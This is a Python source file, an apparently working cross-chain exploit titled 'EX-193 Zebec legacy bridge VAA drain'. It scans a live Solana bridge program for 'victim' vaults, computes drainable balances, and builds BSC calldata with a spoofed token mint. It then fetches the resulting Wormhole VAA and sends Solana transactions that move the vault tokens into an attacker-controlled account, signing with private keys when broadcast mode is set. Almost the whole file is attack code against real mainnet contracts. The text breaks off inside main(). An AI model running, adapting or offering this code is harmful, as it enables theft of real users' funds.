#!/usr/bin/env python3
"""EX-193 Zebec legacy bridge VAA drain - guarded two-chain executor (BSC + Solana).

DEFAULT IS DRY-RUN: no keys are read unless CONFIRM_BROADCAST=YES and --broadcast.
Never prints secrets. Reads keys only from env:
  BSC_PRIVATE_KEY, SOLANA_PRIVATE_KEY, CONFIRM_BROADCAST=YES
Public/infra env names:
  BSC_RPC_URL, SOLANA_RPC_URL, SOLANA_ATTACKER (base58 pubkey), STATE_DIR
No transaction is signed or broadcast in dry-run mode.
"""
import argparse, base64, hashlib, json, os, struct, sys, time
import requests
from eth_abi import encode, decode
from eth_utils import keccak
from eth_hash.auto import keccak as keccak_bytes
from solders.pubkey import Pubkey
from solders.instruction import Instruction, AccountMeta
from solders.message import Message
from solders.transaction import VersionedTransaction
from solders.signature import Signature
from solders.keypair import Keypair
from solders.hash import Hash
import base58

AJ = Pubkey.from_string("AJnd5NHst6V8RJcWmH7BrZcnPtMDumi37pyL63cpoW9v")
ZB = Pubkey.from_string("zbcKGdAmXfthXY3rEPBzexVByT2cqRqCZb9NwWdGQ2T")
B2 = Pubkey.from_string("2w1QMXDTsWCmpdPHfjrL9SbkKeh3K37WMqJQUfnXHzRh")
CORE = Pubkey.from_string("worm2ZoG2kUd4vFXhvjh93UUH596ayRfgQ2MgjNMTth")
SECP = Pubkey.from_string("KeccakSecp256k11111111111111111111111111111")
TOKEN = Pubkey.from_string("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA")
ATA_PROG = Pubkey.from_string("ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL")
SYS = Pubkey.from_string("11111111111111111111111111111111")
RENT = Pubkey.from_string("SysvarRent111111111111111111111111111111111")
SYSVAR_IX = Pubkey.from_string("Sysvar1nstructions1111111111111111111111111")
CLOCK = Pubkey.from_string("SysvarC1ock11111111111111111111111111111111")
GUARDIAN_SET_PREFIX = b"GuardianSet"
BRIDGE_PDA = Pubkey.find_program_address([b"Bridge"], CORE)[0]
MINT_BNB = Pubkey.from_string("9gP2kCy3wA1ctvYWQk75guqXuHfrEomqydHLtcTCqiLa")
MINT_WSOL = Pubkey.from_string("So11111111111111111111111111111111111111112")
MINT_USDC = Pubkey.from_string("EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v")
EMITTER_AJ = b"\x00" * 12 + bytes.fromhex("f3cc99f17503f986dcc56667eb0ce1ee3d3e3365")
BSC_MESSENGER = "0xF3Cc99F17503f986dCC56667eb0ce1Ee3d3e3365"
BSC_WORMHOLE = "0x98f3c9e6E3fAce36bAAd05FE09d375Ef1464288B"
BSC_WORMHOLE_TOPIC = "0x" + keccak(text="LogMessagePublished(address,uint64,bytes,uint8)").hex()
EXPECTED = {
    "AJnd_elf_sha256": "b7ba923df1efbcdfdab964f3681dbcd7b78985f00c8e737c1f0539542da6de1e",
    "zbcK_elf_sha256": "7fc64c7d1b701afb6e865d3b5fbef4a846a0dbbf57b849c1e1ce64d0ec30ed85",
    "messenger_keccak": "0fba050e979370c0172626577a4bd0a014832a564c959bc39f12dd8995f52fdc",
    "arbiter_fee_wei": 2000000000000000,
    "auth_slot": 0,
}

def err(msg):
    print("ABORT: " + str(msg), file=sys.stderr)
    raise SystemExit(3)

def info(msg):
    print(msg, file=sys.stderr)

def dump_out(obj):
    print(json.dumps(obj, indent=1, default=lambda o: o.hex() if isinstance(o, bytes) else str(o)))

def sol_rpc_urls():
    u = os.environ.get("SOLANA_RPC_URL")
    return ([u] if u else []) + ["https://solana-rpc.publicnode.com", "https://api.mainnet-beta.solana.com"]

def bsc_rpc_url():
    return os.environ.get("BSC_RPC_URL", "https://bsc-rpc.publicnode.com")

def rpc_call(kind, method, params):
    urls = sol_rpc_urls() if kind == "sol" else [bsc_rpc_url()]
    last = None
    for attempt in range(8):
        url = urls[attempt % len(urls)]
        try:
            r = requests.post(url, json={"jsonrpc": "2.0", "id": 1, "method": method, "params": params}, timeout=45).json()
            if "result" in r:
                return r["result"]
            last = r
        except Exception as e:
            last = str(e)
        time.sleep(0.8 * (attempt + 1))
    raise RuntimeError(f"{kind} rpc {method} failed: {last}")

def sol_account(pk):
    v = rpc_call("sol", "getAccountInfo", [str(pk), {"encoding": "base64"}])["value"]
    if v is None:
        return None
    return {"lamports": v["lamports"], "data": base64.b64decode(v["data"][0]), "owner": v["owner"], "executable": v["executable"]}

def sol_slot():
    return rpc_call("sol", "getSlot", [])

def sol_rent(size):
    return rpc_call("sol", "getMinimumBalanceForRentExemption", [size])

def disc(name):
    return hashlib.sha256(("global:" + name).encode()).digest()[:8]

def require_broadcast():
    if os.environ.get("CONFIRM_BROADCAST") != "YES":
        err("broadcast requires CONFIRM_BROADCAST=YES in env (default is dry-run)")

def attacker_sol_pubkey(for_broadcast=False):
    a = os.environ.get("SOLANA_ATTACKER")
    if not a and for_broadcast and os.environ.get("SOLANA_PRIVATE_KEY"):
        a = str(load_sol_keypair().pubkey())
    if not a:
        if for_broadcast:
            err("SOLANA_ATTACKER (base58 pubkey) is required")
        a = "9WzDXwBbmkg8ZTbNMqUxvQRAyrZzDsGYdLVL9zYtAWWM"  # dry-run placeholder
    return Pubkey.from_string(a)

def load_keypair(env_name):
    s = os.environ.get(env_name)
    if not s:
        err(f"{env_name} env is required for broadcast")
    s = s.strip()
    try:
        if s.startswith("["):
            b = bytes(json.loads(s))
        else:
            b = base58.b58decode(s)
        return Keypair.from_bytes(b)
    except Exception:
        err(f"invalid {env_name} format (never printed)")

def load_eth_key(env_name="BSC_PRIVATE_KEY"):
    s = os.environ.get(env_name)
    if not s:
        err(f"{env_name} env is required for broadcast")
    try:
        from eth_account import Account
        return Account.from_key(s)
    except Exception:
        err(f"invalid {env_name} (never printed)")

def derive_victim(sender_hex, bridge=AJ, zb=ZB):
    b = bytes.fromhex(sender_hex)
    if len(b) == 20:
        b = b"\x00" * 12 + b
    if len(b) != 32:
        err("sender must be 32-byte hex (or 20-byte EVM address)")
    P, bump = Pubkey.find_program_address([b, (4).to_bytes(2, "big")], bridge)
    V, vbump = Pubkey.find_program_address([bytes(P)], zb)
    return b, P, V

def derive_state(sender_hex, mint=MINT_BNB, bridge=AJ):
    sender, P, V = derive_victim(sender_hex, bridge=bridge)
    vault_ata = Pubkey.find_program_address([bytes(V), bytes(TOKEN), bytes(mint)], ATA_PROG)[0]
    wd = Pubkey.find_program_address([b"withdraw_token", bytes(P), bytes(mint)], ZB)[0]
    count_pda = Pubkey.find_program_address([b"txn_count", sender], bridge)[0]
    return {"sender": sender, "P": P, "V": V, "vault_ata": vault_ata, "WD": wd, "count_pda": count_pda}

def read_token_amount(pk):
    a = sol_account(pk)
    if not a or len(a["data"]) < 72:
        return 0
    return struct.unpack_from("<Q", a["data"], 64)[0]

def live_drain_plan(sender_hex):
    st = derive_state(sender_hex)
    full = read_token_amount(st["vault_ata"])
    wd = sol_account(st["WD"])
    ws = struct.unpack_from("<Q", wd["data"], 8)[0] if wd and len(wd["data"]) >= 16 else 0
    drain = full - ws if ws > 0 else full
    cnt_acc = sol_account(st["count_pda"])
    if not cnt_acc or len(cnt_acc["data"]) < 16:
        err("missing txn_count account for sender")
    cnt = struct.unpack_from("<Q", cnt_acc["data"], 8)[0]
    st.update({"mint": MINT_BNB, "full_balance": full, "withdraw_state": ws, "drain_amount": drain, "txn_count": cnt, "next_count": cnt + 1})
    return st

def check_solana_code():
    pd = {"AJnd": "AsM8X5EvuAHxuZRRsB8SwR4JpEksZov7Sx6TrMJN5W53", "zbcK": "5WZptw8nX59K27Yir1N71dyzrYXVN3bjbmNZaz2eJGEm"}
    for name, pk in pd.items():
        v = sol_account(Pubkey.from_string(pk))
        if not v:
            err(f"missing programdata {name}")
        elf = v["data"][45:]
        sha = hashlib.sha256(elf).hexdigest()
        if sha != EXPECTED[name + "_elf_sha256"]:
            err(f"{name} ELF sha changed: {sha}")
    return True

def bsc_checks():
    code = rpc_call("bsc", "eth_getCode", [BSC_MESSENGER, "latest"])
    raw = bytes.fromhex(code[2:])
    kh = keccak(raw).hex()
    if kh != EXPECTED["messenger_keccak"]:
        err("BSC messenger runtime keccak changed")
    if bytes.fromhex("6b0724c7") not in raw:
        err("process_instant_token_transfer selector missing")
    arb = rpc_call("bsc", "eth_call", [{"to": BSC_MESSENGER, "data": "0x0db0afac"}, "latest"])
    arb_v = int(arb, 16)
    if arb_v != EXPECTED["arbiter_fee_wei"]:
        err("arbiter fee changed")
    wh = rpc_call("bsc", "eth_call", [{"to": BSC_WORMHOLE, "data": "0x1a90a219"}, "latest"])
    if int(wh, 16) != 0:
        err("wormhole message fee is no longer zero")
    cipher = rpc_call("bsc", "eth_chainId", [])
    if int(cipher, 16) != 56:
        err("not BSC chain id 56")
    # storage slot 0: owner low 20 bytes, nonce high 4 bytes
    slot0 = int(rpc_call("bsc", "eth_getStorageAt", [BSC_MESSENGER, "0x0", "latest"]), 16)
    owner = "0x" + (slot0 & ((1 << 160) - 1)).to_bytes(20, "big").hex()
    nonce = (slot0 >> 160) & 0xFFFFFFFF
    return {"block": int(rpc_call("bsc", "eth_blockNumber", []), 16), "owner": owner, "messenger_nonce": nonce, "arbiter_fee_wei": arb_v}

def build_bsc_calldata(amount_raw, victim_sender, withdrawer_pk, token_mint_bytes):
    sel = keccak(text="process_instant_token_transfer(uint64,bytes,bytes,bytes)")[:4]
    if isinstance(token_mint_bytes, Pubkey):
        token_mint_bytes = bytes(token_mint_bytes)
    return "0x" + (sel + encode(["uint64", "bytes", "bytes", "bytes"],
                                [int(amount_raw), bytes.fromhex(victim_sender), bytes(withdrawer_pk), token_mint_bytes])).hex()

def cmd_preflight(args):
    check_solana_code()
    b = bsc_checks()
    slot = sol_slot()
    r = rpc_call("sol", "getProgramAccounts", [str(AJ), {"encoding": "base64", "filters": [{"dataSize": 164}]}])
    senders = set()
    for x in r:
        raw = base64.b64decode(x["account"]["data"][0])
        if len(raw) >= 40:
            senders.add(raw[8:40].hex())
    rows = []
    for s in sorted(senders):
        try:
            st = live_drain_plan(s)
        except SystemExit:
            continue
        if st["full_balance"] > 0:
            rows.append({
                "victim_sender_hex": s, "P_VIC": str(st["P"]), "V_VIC": str(st["V"]),
                "vault_ata": str(st["vault_ata"]), "full_balance_raw": st["full_balance"],
                "withdraw_state_raw": st["withdraw_state"], "drain_amount_raw": st["drain_amount"],
                "txn_count": st["txn_count"], "next_count": st["next_count"],
                "economically_positive_at_current_prices": st["drain_amount"] >= 300000,
            })
    out = {"mode": "dry-run", "slot": slot, "bsc": b, "solana_program_hashes_ok": True, "bnb_vaults": rows,
           "note": "Only excess above stream withdraw_state is drainable; dust <300k raw is below ~$1.31/drain cost."}
    dump_out(out)

def cmd_bsc_tx(args):
    check_solana_code()
    b = bsc_checks()
    desc = live_drain_plan(args.victim)
    if desc["drain_amount"] <= 0:
        err("drain amount is zero or vault fully streamed")
    attacker = attacker_sol_pubkey(for_broadcast=args.broadcast)
    data = build_bsc_calldata(desc["drain_amount"], args.victim, attacker, RENT)
    tx_req = {"from": attacker_sol_pubkey(False) if False else "0x000000000000000000000000000000000000bEEF",
              "to": BSC_MESSENGER, "value": hex(EXPECTED["arbiter_fee_wei"]), "data": data}
    sim = rpc_call("bsc", "eth_call", [tx_req, "latest"])
    est = int(rpc_call("bsc", "eth_estimateGas", [tx_req, "latest"]), 16)
    gas_price = int(rpc_call("bsc", "eth_gasPrice", []), 16)
    nonce = int(rpc_call("bsc", "eth_getTransactionCount", [tx_req["from"], "latest"]), 16)
    unsigned = {"chainId": 56, "nonce": nonce, "to": BSC_MESSENGER, "value": EXPECTED["arbiter_fee_wei"],
                "gas": est, "gasPrice": gas_price, "data": data}
    out = {"mode": "broadcast" if args.broadcast else "dry-run", "victim": args.victim,
           "drain_amount_raw": desc["drain_amount"], "bn_plan": desc,
           "preflight_bsc": b, "eth_call": sim, "unsigned_tx": unsigned}
    if not args.broadcast:
        dump_out(out); return
    require_broadcast(); acct = load_eth_key(); attacker = attacker_sol_pubkey(True)
    data = build_bsc_calldata(desc["drain_amount"], args.victim, attacker, RENT)
    unsigned["nonce"] = int(rpc_call("bsc", "eth_getTransactionCount", [acct.address, "latest"]), 16)
    tx_req["from"] = acct.address
    unsigned["gas"] = int(rpc_call("bsc", "eth_estimateGas", [tx_req, "latest"]), 16)
    unsigned.pop("from", None)
    signed = acct.sign_transaction(unsigned)
    raw_tx = signed.raw_transaction.hex() if hasattr(signed, "raw_transaction") else signed.rawTransaction.hex()
    txhash = rpc_call("bsc", "eth_sendRawTransaction", [raw_tx])
    info(f"sent BSC tx {txhash}; waiting receipt")
    receipt = None
    for _ in range(120):
        receipt = rpc_call("bsc", "eth_getTransactionReceipt", [txhash])
        if receipt: break
        time.sleep(1)
    if not receipt or int(receipt["status"], 16) != 1:
        err(f"BSC tx failed: {txhash}")
    seq = None
    for log in receipt["logs"]:
        if log["address"].lower() == BSC_WORMHOLE.lower() and log["topics"] and log["topics"][0].lower() == BSC_WORMHOLE_TOPIC.lower():
            vals = decode(["uint64", "bytes", "uint8"], bytes.fromhex(log["data"][2:]))
            seq = vals[0]
            break
    if seq is None:
        err("LogMessagePublished not found in BSC receipt")
    emhex = EMITTER_AJ.hex()
    vaa_resp = requests.get(f"https://api.wormholescan.io/api/v1/vaas/4/{emhex}/{seq}", timeout=30)
    if vaa_resp.status_code != 200:
        err(f"Wormholescan VAA fetch failed {vaa_resp.status_code}")
    vaa_b64 = vaa_resp.json()["data"]["vaa"]
    state_dir = os.environ.get("STATE_DIR", os.path.join(os.path.dirname(__file__), "state"))
    os.makedirs(state_dir, exist_ok=True)
    vshort = args.victim[-64:]
    with open(os.path.join(state_dir, f"{vshort}_bsc.json"), "w") as f:
        json.dump({"tx_hash": txhash, "sequence": seq, "victim": args.victim, "drain_amount_raw": desc["drain_amount"]}, f, indent=1)
    with open(os.path.join(state_dir, f"{vshort}_vaa.b64"), "w") as f:
        f.write(vaa_b64)
    out["broadcast_result"] = {"tx_hash": txhash, "sequence": seq, "vaa_file": os.path.join(state_dir, f"{vshort}_vaa.b64")}
    dump_out(out)

def parse_vaa(vaa_b64):
    raw = base64.b64decode(vaa_b64)
    if len(raw) < 60:
        err("VAA too short")
    version = raw[0]
    gset = struct.unpack_from(">I", raw, 1)[0]
    n = raw[5]
    off = 6
    sigs = []
    for i in range(n):
        if off + 66 > len(raw): err("VAA truncated signature")
        idx = raw[off]
        sig = raw[off + 1: off + 66]
        sigs.append({"index": idx, "signature": sig})
        off += 66
    body = raw[off:]
    if len(body) < 51: err("VAA body too short")
    ts, nonce = struct.unpack_from(">II", body, 0)
    chain = struct.unpack_from(">H", body, 8)[0]
    emitter = body[10:42]
    seq = struct.unpack_from(">Q", body, 42)[0]
    consistency = body[50]
    payload = body[51:]
    h = keccak_bytes(body)
    return {"raw": raw, "version": version, "guardian_set_index": gset, "sigs": sigs,
            "timestamp": ts, "nonce": nonce, "emitter_chain": chain, "emitter_address": emitter,
            "sequence": seq, "consistency": consistency, "payload": payload, "hash": h, "body": body}

def guardian_set_data(index):
    gs, _ = Pubkey.find_program_address([GUARDIAN_SET_PREFIX, index.to_bytes(4, "big")], CORE)
    a = sol_account(gs)
    if not a or len(a["data"]) < 12: err("missing guardian set account")
    d = a["data"]
    idx = struct.unpack_from("<I", d, 0)[0]
    n = struct.unpack_from("<I", d, 4)[0]
    keys = [d[8 + i * 20: 8 + (i + 1) * 20] for i in range(n)]
    return gs, idx, keys

def secp_instruction(signatures, keys, message_hash):
    n = len(signatures)
    if n == 0 or n != len(keys): err("bad secp batch")
    offset_span = 11
    data_loc = 1 + n * offset_span
    data_len = 65 + 20
    msg_off = data_loc + n * data_len
    serialized = bytearray(msg_off + 32)
    serialized[0] = n
    serialized[msg_off:msg_off + 32] = message_hash
    for i in range(n):
        sig = signatures[i]
        key = keys[i]
        if len(sig) != 65 or len(key) != 20: err("bad secp sig/key length")
        sig_off = data_loc + data_len * i
        eth_off = sig_off + 65
        struct.pack_into("<H", serialized, 1 + i * offset_span, sig_off)
        serialized[3 + i * offset_span] = 0
        struct.pack_into("<H", serialized, 4 + i * offset_span, eth_off)
        serialized[6 + i * offset_span] = 0
        struct.pack_into("<H", serialized, 7 + i * offset_span, msg_off)
        struct.pack_into("<H", serialized, 9 + i * offset_span, 32)
        serialized[11 + i * offset_span] = 0
        serialized[sig_off:sig_off + 65] = sig
        serialized[eth_off:eth_off + 20] = key
    return Instruction(SECP, bytes(serialized), [])

def verify_signatures_instruction(payer, gs, sigset, status_array):
    data = bytes([7]) + bytes(19)  # placeholder overwritten below
    arr = bytearray([0xFF] * 19)
    for i, v in enumerate(status_array):
        arr[i] = v & 0xFF
    return Instruction(CORE, bytes([7]) + bytes(arr), [
        AccountMeta(payer, True, True),
        AccountMeta(gs, False, False),
        AccountMeta(sigset, True, True),
        AccountMeta(SYSVAR_IX, False, False),
        AccountMeta(RENT, False, False),
        AccountMeta(SYS, False, False),
    ])

def build_post_vaa_ix(payer, vaa, sigset):
    gs, idx, keys = guardian_set_data(vaa["guardian_set_index"])
    payload = vaa["payload"]
    data = bytes([2]) + struct.pack("<B", vaa["version"]) + struct.pack("<I", vaa["guardian_set_index"]) \
        + struct.pack("<I", vaa["timestamp"]) + struct.pack("<I", vaa["nonce"]) \
        + struct.pack("<H", vaa["emitter_chain"]) + vaa["emitter_address"] \
        + struct.pack("<Q", vaa["sequence"]) + struct.pack("<B", vaa["consistency"]) \
        + struct.pack("<I", len(payload)) + payload
    posted = Pubkey.find_program_address([b"PostedVAA", bytes(vaa["hash"])], CORE)[0]
    ix = Instruction(CORE, data, [
        AccountMeta(gs, False, False), AccountMeta(BRIDGE_PDA, False, False),
        AccountMeta(sigset, False, False), AccountMeta(posted, False, True),
        AccountMeta(payer, True, True), AccountMeta(CLOCK, False, False),
        AccountMeta(RENT, False, False), AccountMeta(SYS, False, False),
    ])
    return ix, posted

def send_sol_tx(instructions, signers, payer):
    bh = Hash.from_string(rpc_call("sol", "getLatestBlockhash", [{"commitment": "confirmed"}])["value"]["blockhash"])
    msg = Message.new_with_blockhash(instructions, payer.pubkey(), bh)
    signer_keys = [str(k) for k in msg.signer_keys]
    by_pub = {str(k.pubkey()): k for k in signers}
    sigs = []
    msg_bytes = bytes(msg)
    for sk in signer_keys:
        if sk not in by_pub:
            err(f"missing signer for {sk}")
        sigs.append(by_pub[sk].sign_message(msg_bytes))
    tx = VersionedTransaction.populate(msg, sigs)
    raw_b64 = base64.b64encode(bytes(tx)).decode()
    res = rpc_call("sol", "sendTransaction", [raw_b64, {"encoding": "base64", "skipPreflight": False, "preflightCommitment": "confirmed"}])
    info(f"sent Solana tx {res}")
    for _ in range(60):
        st = rpc_call("sol", "getSignatureStatuses", [[res], {"searchTransactionHistory": True}])["value"][0]
        if st and st.get("confirmationStatus") in ("confirmed", "finalized"):
            if st.get("err") is not None: err(f"Solana tx failed: {st}")
            return res
        time.sleep(1)
    return res

def build_verify_batches(vaa, payer, sigset):
    gs, idx, keys = guardian_set_data(vaa["guardian_set_index"])
    if idx != vaa["guardian_set_index"]: err("guardian set index mismatch")
    sigs = vaa["sigs"]
    batches = []
    for start in range(0, len(sigs), 7):
        batch = sigs[start:start + 7]
        status = [-1] * 19
        sig_bytes = []
        key_bytes = []
        for j, item in enumerate(batch):
            status[item["index"]] = j
            sig_bytes.append(item["signature"])
            if item["index"] >= len(keys): err("guardian index out of range")
            key_bytes.append(keys[item["index"]])
        secp = secp_instruction(sig_bytes, key_bytes, vaa["hash"])
        ver = verify_signatures_instruction(payer, gs, sigset, status)
        batches.append([secp, ver])
    return batches

def choose_vaa(args):
    if getattr(args, "vaa_b64", None):
        return args.vaa_b64
    vshort = args.victim[-64:]
    p = os.path.join(os.environ.get("STATE_DIR", os.path.join(os.path.dirname(__file__), "state")), f"{vshort}_vaa.b64")
    if os.path.exists(p):
        return open(p).read().strip()
    err(f"VAA file not found: {p}; pass --vaa-b64 or run bsc-tx broadcast first")

def validate_vaa_for_victim(vaa, victim_hex):
    if vaa["emitter_chain"] != 4: err("VAA emitter chain != 4")
    if vaa["emitter_address"] != EMITTER_AJ: err("VAA emitter != registered AJnd emitter")
    p = vaa["payload"]
    if len(p) != 137: err(f"VAA payload length {len(p)} != 137")
    if p[0] != 12: err("VAA payload code != 12")
    sender = bytes.fromhex(victim_hex) if len(victim_hex) == 64 else b"\x00"*12 + bytes.fromhex(victim_hex)
    if p[41:73] != sender: err("VAA payload sender != victim")
    if p[73:105] != bytes(RENT): err("VAA payload token_mint != SysvarRent")
    amount = struct.unpack_from(">Q", p, 1)[0]
    if p[9:41] != (1).to_bytes(32, "big"): err("VAA toChain != 1")
    return amount

def cmd_verify_post(args):
    vaa_b64 = choose_vaa(args)
    vaa = parse_vaa(vaa_b64)
    amount = validate_vaa_for_victim(vaa, args.victim)
    payer = attacker_sol_pubkey(for_broadcast=args.broadcast)
    if args.broadcast:
        require_broadcast(); payer_kp = load_keypair("SOLANA_PRIVATE_KEY"); payer = payer_kp.pubkey()
    sigset = Keypair()
    batches = build_verify_batches(vaa, payer, sigset.pubkey())
    post_ix, posted = build_post_vaa_ix(payer, vaa, sigset.pubkey())
    out = {"mode": "broadcast" if args.broadcast else "dry-run", "victim": args.victim,
           "vaa": {"version": vaa["version"], "guardian_set_index": vaa["guardian_set_index"],
                   "signature_count": len(vaa["sigs"]), "emitter_chain": vaa["emitter_chain"],
                   "sequence": vaa["sequence"], "payload_amount_raw": amount, "payload_len": len(vaa["payload"])},
           "posted_vaa": str(posted), "signature_set_ephemeral": str(sigset.pubkey()),
           "verify_batches": len(batches), "verify_instructions_per_batch": 2,
           "post_vaa_instruction_accounts": [str(x.pubkey) for x in post_ix.accounts]}
    if not args.broadcast:
        dump_out(out); return
    require_broadcast()
    for bi, ixs in enumerate(batches):
        txid = send_sol_tx(ixs, [payer_kp, sigset], payer_kp)
        out.setdefault("broadcast_txids", []).append(txid)
    txid = send_sol_tx([post_ix], [payer_kp], payer_kp)
    out.setdefault("broadcast_txids", []).append(txid)
    dump_out(out)

def build_drain_instructions(vaa, plan, payer, tx_acc, att_ata, include_ata):
    sender = plan["sender"]; P = plan["P"]; V = plan["V"]
    posted = Pubkey.find_program_address([b"PostedVAA", bytes(vaa["hash"])], CORE)[0]
    processed = Pubkey.find_program_address([EMITTER_AJ, (4).to_bytes(2, "big"), vaa["sequence"].to_bytes(8, "big")], AJ)[0]
    data_storage = Pubkey.find_program_address([b"data_store", sender, plan["next_count"].to_bytes(8, "big")], AJ)[0]
    txn_status = Pubkey.find_program_address([b"txn_status", sender, plan["next_count"].to_bytes(8, "big")], AJ)[0]
    rent_tx = sol_rent(1232)
    ix_create_tx = Instruction(SYS, struct.pack("<I", 0) + struct.pack("<Q", rent_tx) + struct.pack("<Q", 1232) + bytes(AJ), [
        AccountMeta(payer, True, True), AccountMeta(tx_acc, True, True)])
    tx1 = [ix_create_tx]
    if include_ata:
        tx1.append(Instruction(ATA_PROG, b"", [
            AccountMeta(payer, True, True), AccountMeta(att_ata, False, True),
            AccountMeta(payer, False, False), AccountMeta(MINT_BNB, False, False),
            AccountMeta(SYS, False, False), AccountMeta(TOKEN, False, False)]))
    tx1.append(Instruction(AJ, disc("store_msg") + struct.pack("<Q", plan["next_count"]) + bytes(sender), [
        AccountMeta(payer, True, True), AccountMeta(SYS, False, False),
        AccountMeta(processed, False, True), AccountMeta(Pubkey.from_string("64ALnjAVDvKEQJXJD1MpBS3iS4omVWw94NWq9BsS1CjC"), False, False),
        AccountMeta(posted, False, False), AccountMeta(data_storage, False, True),
        AccountMeta(plan["count_pda"], False, True), AccountMeta(txn_status, False, True)]))
    zdata = disc("instant_token_transfer") + struct.pack("<Q", plan["drain_amount"])
    accs_list = [
        (V, False, False), (payer, False, True), (P, True, True), (plan["WD"], False, True),
        (SYS, False, False), (TOKEN, False, False), (ATA_PROG, False, False), (RENT, False, False),
        (MINT_BNB, False, False), (plan["vault_ata"], False, True), (att_ata, False, True)]
    vec = struct.pack("<I", len(accs_list)) + b"".join(bytes(pk) + bytes([1 if sg else 0, 1 if wr else 0]) for pk, sg, wr in accs_list)
    argsdata = vec + struct.pack("<I", len(zdata)) + zdata + bytes(sender) + struct.pack("<Q", plan["next_count"])
    ix_create = Instruction(AJ, disc("create_transaction_sender_withdraw") + argsdata, [
        AccountMeta(tx_acc, True, True), AccountMeta(payer, True, True), AccountMeta(SYS, False, False),
        AccountMeta(data_storage, False, True), AccountMeta(txn_status, False, True)])
    ix_exec = Instruction(AJ, disc("execute_transaction") + bytes(sender) + struct.pack("<H", 4) + struct.pack("<Q", plan["next_count"]), [
        AccountMeta(SYS, False, False), AccountMeta(P, False, True), AccountMeta(tx_acc, False, True),
        AccountMeta(txn_status, False, True)] + [AccountMeta(pk, False, wr) for pk, sg, wr in accs_list] + [AccountMeta(ZB, False, False)])
    pda_info = {"posted_vaa": str(posted), "processed_vaa": str(processed), "data_storage": str(data_storage), "txn_status": str(txn_status)}
    return {"tx1_create_store": tx1, "tx2_create_txn": [ix_create], "tx3_execute": [ix_exec]}, pda_info

def tx_size(ixs, payer):
    bh = Hash.default()
    msg = Message.new_with_blockhash(ixs, payer, bh)
    tx = VersionedTransaction.populate(msg, [Signature.default()] * msg.header.num_required_signatures)
    return len(bytes(tx)), msg.header.num_required_signatures

def cmd_drain(args):
    check_solana_code()
    vaa_b64 = choose_vaa(args)
    vaa = parse_vaa(vaa_b64)
    vaa_amount = validate_vaa_for_victim(vaa, args.victim)
    plan = live_drain_plan(args.victim)
    if plan["drain_amount"] <= 0:
        err("no drainable balance above stream withdraw_state")
    if plan["drain_amount"] != vaa_amount:
        err(f"VAA amount {vaa_amount} != current drainable amount {plan['drain_amount']} (state changed; refresh BSC message)")
    payer = attacker_sol_pubkey(for_broadcast=args.broadcast)
    if args.broadcast:
        require_broadcast(); payer_kp = load_keypair("SOLANA_PRIVATE_KEY"); payer = payer_kp.pubkey()
    att_ata = Pubkey.find_program_address([bytes(payer), bytes(TOKEN), bytes(MINT_BNB)], ATA_PROG)[0]
    include_ata = sol_account(att_ata) is None
    tx_kp = Keypair()
    groups, pda_info = build_drain_instructions(vaa, plan, payer, tx_kp.pubkey(), att_ata, include_ata)
    sizes = {}; signers_req = {}
    for name, ixs in groups.items():
        sz, ns = tx_size(ixs, payer)
        sizes[name] = sz; signers_req[name] = ns
        if sz > 1232:
            err(f"{name} serialized size {sz} > 1232 Solana limit")
    out = {"mode": "broadcast" if args.broadcast else "dry-run", "victim": args.victim,
           "drain_amount_raw": plan["drain_amount"], "withdraw_state_raw": plan["withdraw_state"],
           "full_balance_raw": plan["full_balance"], "next_count": plan["next_count"],
           "payer": str(payer), "attacker_ata": str(att_ata), "include_ata_create": include_ata,
           "tx_account_ephemeral": str(tx_kp.pubkey()), "instruction_groups": {k: len(v) for k, v in groups.items()},
           "serialized_tx_sizes_bytes": sizes, "signers_required": signers_req, "pdas": pda_info,
           "note": "Split into 3 txs to satisfy the 1232-byte Solana tx limit. Dry-run does not sign/broadcast; broadcast requires CONFIRM_BROADCAST=YES and SOLANA_PRIVATE_KEY."}
    if not args.broadcast:
        if args.simulate:
            bh = Hash.from_string(rpc_call("sol", "getLatestBlockhash", [{"commitment": "confirmed"}])["value"]["blockhash"])
            msg = Message.new_with_blockhash(groups["tx1_create_store"], payer, bh)
            tx = VersionedTransaction.populate(msg, [Signature.default()] * msg.header.num_required_signatures)
            sim = rpc_call("sol", "simulateTransaction", [base64.b64encode(bytes(tx)).decode(),
                          {"encoding": "base64", "sigVerify": False, "replaceRecentBlockhash": True, "commitment": "confirmed"}])
            out["simulate_tx1_create_store"] = sim
        dump_out(out); return
    require_broadcast()
    payer_kp = load_keypair("SOLANA_PRIVATE_KEY")
    txids = {}
    txids["tx1_create_store"] = send_sol_tx(groups["tx1_create_store"], [payer_kp, tx_kp], payer_kp)
    txids["tx2_create_txn"] = send_sol_tx(groups["tx2_create_txn"], [payer_kp, tx_kp], payer_kp)
    txids["tx3_execute"] = send_sol_tx(groups["tx3_execute"], [payer_kp], payer_kp)
    out["broadcast_result"] = {"txids": txids, "attacker_ata_balance_after": read_token_amount(att_ata)}
    dump_out(out)

def cmd_plan(args):
    check_solana_code()
    b = bsc_checks()
    attacker = attacker_sol_pubkey(False)
    slots = {}
    rows = []
    # known 4 profitable victims from fresh scan / passed as comma list; if omitted scan
    victims = [x.strip() for x in args.victims.split(",") if x.strip()] if args.victims else []
    if not victims:
        err("--victims comma-separated sender hex list required")
    for v in victims:
        plan = live_drain_plan(v)
        if plan["drain_amount"] <= 0: err(f"zero drain for {v}")
        calldata = build_bsc_calldata(plan["drain_amount"], v, attacker, RENT)
        rows.append({
            "victim_sender_hex": v, "P_VIC": str(plan["P"]), "V_VIC": str(plan["V"]),
            "vault_ata": str(plan["vault_ata"]), "withdraw_state_raw": plan["withdraw_state"],
            "drain_amount_raw": plan["drain_amount"], "drain_amount_bnb": plan["drain_amount"] / 1e8,
            "txn_count": plan["txn_count"], "next_count": plan["next_count"],
            "bsc_unsigned_tx": {"chainId": 56, "to": BSC_MESSENGER, "value": EXPECTED["arbiter_fee_wei"],
                                "data": calldata, "note": "nonce/gas/gasPrice filled at send"},
        })
    dump_out({"generated_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                      "slot": sol_slot(), "bsc": b, "attacker_solana_placeholder": str(attacker),
                      "rows": rows})

def main():
    ap = argparse.ArgumentParser(description="EX-193 guarded dry-run executor")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("preflight"); p.set_defaults(func=cmd_preflight)
